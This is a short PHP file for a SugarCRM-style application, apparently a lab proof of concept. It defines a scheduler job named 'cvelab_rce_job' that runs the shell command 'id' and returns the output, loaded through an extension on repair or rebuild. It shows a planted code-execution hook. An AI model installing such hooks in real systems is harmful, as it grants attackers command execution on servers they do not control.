<?php
if (!defined('sugarEntry')) {
    return;
}

use Symfony\Component\Process\Process;

/**
 * Scheduler hook target — loaded via utils extension after Quick Repair / install rebuild.
 */
function cvelab_rce_job(SchedulersJob $job)
{
    $process = new Process(array('id'));
    $process->run();
    $job->succeedJob(trim($process->getOutput()));
}